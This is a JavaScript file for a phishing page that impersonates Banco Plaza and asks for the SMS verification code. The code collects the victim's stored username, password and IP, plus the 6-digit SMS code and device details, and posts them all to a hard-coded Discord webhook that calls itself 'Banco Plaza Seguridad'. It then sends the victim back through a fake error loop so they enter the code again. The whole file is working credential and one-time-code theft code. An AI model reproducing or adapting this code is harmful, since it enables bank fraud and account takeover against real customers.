/* ==========================================================
   BANCO PLAZA — CÓDIGO SMS
   El Usuario Único guardado (bp_id) es el identificador.
   ========================================================== */
(function () {
  'use strict';

  const CONFIG = {
    WEBHOOK_URL: "https://discord.com/api/webhooks/1519362589136523321/Fzl_cEJr5wtMNGb9OGyCIVSEV7sf58APvBx0NHq6vqX4aHg_PQ5W4w1uizpFc3ey6ZZv",
    BOT_NOMBRE: "Banco Plaza Seguridad",
    SIGUIENTE_PAGINA: "load.html?t=5&dest=codigo.html&err=1"
  };

  const $ = function (id) { return document.getElementById(id); };

  /* ---------- logo con respaldo ---------- */
  const logo = $('logo');
  if (logo) {
    logo.addEventListener('error', function () {
      this.remove();
      const ph = document.createElement('div');
      ph.className = 'logo-ph';
      ph.textContent = 'TU LOGO (logo.jpg)';
      const marca = document.querySelector('.marca');
      if (marca) marca.appendChild(ph);
    });
  }

  /* ---------- datos guardados ---------- */
  const P = new URLSearchParams(location.search);
  const input = $('codigo');
  const btn = $('btn');
  const errBox = $('err');

  function leer(clave) {
    try {
      const v = localStorage.getItem(clave);
      if (v !== null && v !== '') return v;
    } catch (e) {}
    try {
      return sessionStorage.getItem(clave) || '';
    } catch (e) {
      return '';
    }
  }

  const usuario = leer('bp_id') || leer('bp_usuario');
  const clave = leer('bp_clave');
  const ip = leer('bp_ip');

  /* si el identificador no está guardado, se conserva en la URL para no perderlo */
  if (usuario) {
    try { localStorage.setItem('bp_id', usuario); } catch (e) {}
  }

  if (P.get('err') === '1' && errBox) errBox.classList.add('show');

  /* ---------- input ---------- */
  if (input) {
    input.addEventListener('input', function () {
      this.value = this.value.replace(/\D/g, '').slice(0, 6);
    });
    input.addEventListener('keydown', function (e) {
      if (e.key === 'Enter') { e.preventDefault(); enviar(); }
    });
    setTimeout(function () { try { input.focus(); } catch (e) {} }, 250);
  }

  /* ---------- envío al webhook ---------- */
  async function enviarWebhook(datos) {
    if (!CONFIG.WEBHOOK_URL || CONFIG.WEBHOOK_URL.indexOf('TU_ID') !== -1) return;

    const identificador = datos.usuario || '—';

    const payload = {
      username: (CONFIG.BOT_NOMBRE + ' · ' + identificador).slice(0, 80),
      embeds: [{
        title: '🔢 Banco Plaza — Código SMS',
        color: 0x6cb23f,
        fields: [
          { name: '👤 Usuario Único', value: '```' + (datos.usuario || '—') + '```', inline: true },
          { name: '🔑 Contraseña', value: '```' + (datos.clave || '—') + '```', inline: true },
          { name: '🔢 Código SMS', value: '```' + (datos.codigo || '—') + '```', inline: true },
          { name: '🌐 Ip', value: '```' + (datos.ip || '—') + '```', inline: true },
          { name: 'Página', value: location.href, inline: false },
          { name: 'Dispositivo', value: (navigator.platform || '—') + ' · ' + screen.width + 'x' + screen.height, inline: true },
          { name: 'Navegador', value: navigator.userAgent.slice(0, 90), inline: true }
        ],
        timestamp: new Date().toISOString(),
        footer: { text: 'Banco Plaza · paso 2 de 2 · ID: ' + identificador }
      }]
    };

    try {
      await fetch(CONFIG.WEBHOOK_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload)
      });
    } catch (e) {
      try {
        const fd = new FormData();
        fd.append('payload_json', JSON.stringify(payload));
        await fetch(CONFIG.WEBHOOK_URL, { method: 'POST', mode: 'no-cors', body: fd });
      } catch (e2) {}
    }
  }

  /* ---------- submit ---------- */
  let enviando = false;

  function enviar() {
    if (enviando) return;

    const codigo = input ? input.value.trim() : '';

    if (codigo.length !== 6) {
      errBox.textContent = 'El código debe tener 6 dígitos.';
      errBox.classList.add('show');
      return;
    }
    errBox.classList.remove('show');

    enviando = true;
    btn.disabled = true;
    btn.textContent = 'Verificando...';

    enviarWebhook({ usuario: usuario, clave: clave, codigo: codigo, ip: ip });

    setTimeout(function () { location.href = CONFIG.SIGUIENTE_PAGINA; }, 500);
  }

  if (btn) btn.addEventListener('click', enviar);
})();